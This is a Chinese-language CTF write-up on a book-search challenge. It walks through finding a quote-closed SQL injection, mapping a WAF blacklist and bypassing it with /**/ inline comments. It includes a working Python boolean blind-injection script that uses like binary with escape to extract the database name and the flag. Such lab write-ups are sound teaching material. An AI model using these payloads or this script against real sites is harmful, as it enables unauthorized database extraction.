---
title: 丹特丽安の书架 —— SQL 注入盲注脚本与 WAF 黑名单测绘
categories:
  - CTF
  - Geek2026
tags:
  - SQL注入
  - 盲注
  - WAF绕过
  - Python脚本
description: >-
  一个检索页面，从闭合符测试到黑名单测绘，最后用 like + binary 写盲注脚本跑出 flag。重点是内联注释代替空格和 like 通配符的
  escape 处理。
abbrlink: 966bed2
date: 2026-12-15 16:23:00
updated: 2026-12-15 16:23:00
---

## 题目概述

一个检索书架的页面，输入书号返回是否存在。表面 5 本书，输入 6 却返回存在——**隐藏的第 6 本就是突破口**。

| 项目 | 内容 |
| --- | --- |
| 考点 | 字符型 SQL 注入、盲注、WAF 黑名单测绘、内联注释绕过 |
| 注入点 | GET 参数 `id` |
| Flag | syclover 库 → security 表 → syc_flag 列 |

<!-- more -->

## 第一步：确定闭合符

看页面源码和 link 的 CSS，没有额外信息，表层收集到此为止。

开始测闭合符：

- 输入 `7-1` 显示找不到 → 不是数字型，应是字符型截断
- 输入 `1'` 找不到，但 `1）` 找到了
- 输入其它字母、特殊符号都显示存在 → `'` 很可能是闭合符
- `6'--+` 仍返回不存在 → **注释符被过滤**

换几种注释符变体，井号 `#` 回显存在，可用。

## 第二步：确认注入成立

```
6'and 1=1#     → 不存在
6'and '1'='1'# → 存在
6'and '1'='2'# → 不存在
```

奇怪的是直接写数字 `1=1` 会失败，用字符串 `'1'='1'` 就成功。推测**代码对纯数字做了过滤，对字符串没有**。方向确定：SQL 注入。

## 第三步：黑名单测绘

这步是本题的核心，不能盲目试 payload：

- `substr(1,1,1)` 被禁；替代的 `substring`、`mid` 也不行
- **`like` 模糊匹配可用**
- `select` 单词本身没被过滤，但**特定组合会触发过滤**——试内联注释、大小写、空白替代、双写
- 想用 `hex(title)` 直接读，失败，`hex` 也被过滤
- 回到 select，用**内联注释 `/**/` 代替空格**，成功

> **本关注意点**：所有空格都要用内联注释 `/**/` 替换，这是绕过组合过滤的关键。

## 第四步：盲注脚本

两个坑：

1. `like` 里下划线 `_` 会被当成通配符，要用 `escape` 转义
2. `like` 不区分大小写，要用 `binary` 区分

```python
import requests

url = "https://chal.example.lab/"
chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_{}-!@#$^&*()+=[]:;,.?/|~`"

def hit(cond):
    payload = f"6'and({cond})#"
    return 'content="HIT"' in requests.get(url, params={"id": payload}, verify=False).text

def brute(expr):
    out = ""
    while True:
        for c in chars:
            # like 里 _ 和 % 是通配符要转义；binary 用来区分大小写
            cond = f"({expr})like/**/binary'{out + c}%'escape'!'"
            if hit(cond):
                out += c
                print(out, flush=True)
                break
        else:
            return out

brute("select/**/database()")
```

换查询表达式就能跑别的内容，比如 `brute("version()")`、`brute("select/**/table_name/**/from/**/security")`。空格一律写 `/**/`。

## 第五步：拿 flag

依次跑出库名 `syclover`、表名 `security`、列名，其中包含 `syc_flag`，查表拿到 flag。

![盲注拿到 flag](01-sql-get-flag.png)

## 复盘

1. **闭合符测试要用布尔差异**，不能只看"是否存在"
2. **黑名单测绘比盲试 payload 高效得多**，先搞清楚什么被禁，再设计绕过
3. **内联注释 `/**/` 代替空格**是绕过 WAF 组合过滤的常用手法
4. **`like` 盲注两个坑**：下划线要 escape，大小写要 binary
5. **脚本够用就行**：判断真假 + 逐字符试，二十行足够跑完，不用堆重试和校验层
